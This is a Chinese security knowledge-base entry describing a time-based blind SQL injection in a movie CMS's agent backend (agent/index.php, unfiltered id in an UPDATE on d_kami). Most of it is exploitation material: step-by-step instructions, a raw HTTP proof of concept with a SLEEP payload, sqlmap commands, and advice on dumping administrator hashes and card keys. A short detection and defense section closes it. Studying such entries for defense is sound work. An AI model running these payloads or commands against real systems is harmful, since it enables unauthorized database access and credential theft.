---
id: web-generic-sqli-moviecms-agent-index-kami-id-update-timeblind
title: 电影 CMS 代理后台 agent/index.php：type=Sell/close 的 id 未过滤直拼 UPDATE d_kami，注册代理后 SQL 注入（sqlmap 时间盲注）
type: scenario
domain: web
path: web/generic/sqli
technique: agent-index-kami-update-id-sqli-timeblind
tags:
- php
- sqli
- mysql
- update
- time-blind
- sqlmap
- intval
- agent
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1324
  verified_at: '2026-12-16T16:22:14+08:00'
  notes: '已对照原文与图03核对：agent/index.php type=Sell/close 分支把 $_GET[''id''] 直接拼入 UPDATE d_kami SET km_sell=1/0 WHERE km_id=''<id>''；原文建议注册代理后用 sqlmap -u .../agent/index.php?type=Sell&id=123 --random-agent --cookie=PHPSESSID -p id --risk 3 --dbs，图03 输出 Type: AND/OR time-based blind、MySQL >= 5.0.12、Payload type=Sell&id=123'' OR SLEEP(5) AND ''AunI''=''AunI，与卡内一致。无版本/CVE，无 sources 字段，路径 web/generic/sqli 合法，无比赛名；dedup2 判 new，top related 为 TinyShop 不同应用/业务，差异成立；dup-scan.json 无本篇 pair。未验证点：未实机复现，原文明说代理需注册但未贴注册细节。'
url: /docs/web/generic/sqli/web-generic-sqli-moviecms-agent-index-kami-id-update-timeblind/
draft: false
kb_aliases:
- agent/index.php SQL 注入
- d_kami km_id 注入
- type=Sell id 时间盲注
- 电影CMS 代理 SQL 注入
- sqlmap SLEEP 卡密 update id
---

## 一句话结论

电影 CMS 代理（agent）后台的 `agent/index.php` 在 `type=Sell` 与 `type=close` 分支里，把 `$_GET['id']` 不做任何过滤直接拼进 `UPDATE d_kami SET km_sell=1/0 WHERE km_id ='<id>'`；只要先注册一个代理账号进入代理功能，`id` 即可构造 SQL 注入（单引号闭合字符串），原文用 `sqlmap -u "http://.../tuana/agent/index.php?type=Sell&id=123" --cookie="PHPSESSID=..." -p id --risk 3` 打出 `AND/OR time-based blind`、`MySQL >= 5.0.12 OR time-based blind`（payload `type=Sell&id=123' OR SLEEP(5) AND 'AunI'='AunI`），`type=close` 分支同理。

## 原理

- **source**：`$cm->query("UPDATE d_kami SET km_sell=1 WHERE km_id ='".$_GET['id']."'");`（Sell）与 `... km_sell=0 WHERE km_id ='".$_GET['id']."'`（close）——`id` 位于单引号字符串内，未 `intval`/`addslashes`/预处理，也没有校验 `$_GET['id']` 是否数字。
- **why 注入**：`id=123'` 可闭合字符串；`id=123' OR SLEEP(5) AND 'AunI'='AunI` 改变 WHERE 布尔/时间条件，UPDATE 执行与否都会等 5 秒，形成时间盲注 oracle（sqlmap 报 Type: AND/OR time-based blind）。UPDATE 语句同样能注入，若权限足够还可子查询取值或堆叠（依驱动）。
- **认证前提**：该文件在 `agent/` 代理后台，`dzsck.php` 校验代理登录；但“因为是代理的功能，所以要先注册一个代理，直接注册就行”（原文），因此对攻击者门槛极低——自行注册代理即可利用。
- **数据表**：`d_kami`（卡密表，`km_id`、`km_sell`、`km_uid` 等），`d_adminuser`（管理员表）在文件后部用 `$_SESSION["adminid"]` 查询，说明同文件还处理卡密与代理分成等业务。
- **边界**：错误不回显（原文用时间盲注而非报错/联合），需要时间盲注跑数据；UPDATE 行数有限但可 `OR`/子查询拼条件利用。

## 触发条件

- 目标存在该电影 CMS，代理入口 `/tuana/agent/index.php` 可访问；
- 攻击者能自行注册代理账号（或已获得代理会话 Cookie）；`$_SESSION["adminid"]` 有效；
- `type=Sell` 或 `type=close` 且 `id` 非空，进入拼接 `UPDATE` 分支；
- 目标 MySQL，支持 `SLEEP()`（>=5.0.12）。

## 利用步骤

1. 前台注册一个代理账号并登录，抓包拿到代理后台 Cookie（`PHPSESSID=...`）；
2. 确认注入点：`GET /tuana/agent/index.php?type=Sell&id=123`（返回 `tiao("已复制好，可贴粘。","index.php")` 页面）；
3. `id=123'` 观察异常/延时；用 `id=123' OR SLEEP(5) AND 'AunI'='AunI` 对比响应时间确认；
4. sqlmap 跑库/表/数据：
   ```
   sqlmap -u "http://192.168.0.100/tuana/agent/index.php?type=Sell&id=123" \
     --random-agent --cookie="PHPSESSID=<代理会话>" -p id --risk 3 --dbs
   ```
   原文输出：Parameter: id (GET) → Type: AND/OR time-based blind → Title: MySQL >= 5.0.12 OR time-based blind → Payload: `type=Sell&id=123' OR SLEEP(5) AND 'AunI'='AunI` → DBMS MySQL；
5. `type=close&id=...` 同一注入点（原文指出）；
6. 可继续 `--tamper`/`--technique=T` 盲注拖 `d_adminuser` 管理员哈希、`d_kami` 卡密等。

## PoC

```http
GET /tuana/agent/index.php?type=Sell&id=123%27%20OR%20SLEEP(5)%20AND%20%27AunI%27=%27AunI HTTP/1.1
Host: target
Cookie: PHPSESSID=<代理会话>
```

```bash
sqlmap -u "http://192.168.0.100/tuana/agent/index.php?type=Sell&id=123" \
  --random-agent --cookie="PHPSESSID=j3...963" -p id --risk 3 --dbs
```

## 变体与关联

- **同类“UPDATE 语句 id 注入”**：[[web-generic-sqli-xhcms-editsoft-install-union-error-injection]]（xhcms 的 id 直拼 SQL 联合注入）、[[web-generic-sqli-seacms-dmku-unauth-danmaku-edit]]（弹幕 edit 拼 cid/text/color，未授权）。
- **盲注技巧**：[[web-generic-sqli-boolean-blind-true-conditional-timeout-exception-oracle-binary-search]]（布尔/时间二分为主）；sqlmap 时间盲注命令参考 [[web-generic-sqli-lylme-client-ip-insert-timeblind]] 中 `SLEEP()`/`exp(999)` 思路。
- **业务含义**：`UPDATE d_kami SET km_sell` 控制卡密“已复制/下架”状态，可配合卡密业务进一步篡改。

## 检测与防御

- SQL 全部使用预处理/参数化（PDO prepared / `mysqli->prepare`），至少 `intval($_GET['id'])`；
- 数据库账号最小权限，连接账号仅授予业务库所需；
- 检测：访问日志 `/agent/index.php` 的 `id` 含空格/单引号/`SLEEP`/`OR`；WAF 规则拦 `SLEEP(`、`AND 'x'='x`；
- 代理注册加审核与验证码，避免任意自助注册=自助进注入点；
- 监控 UPDATE 频率/异常延时查询。
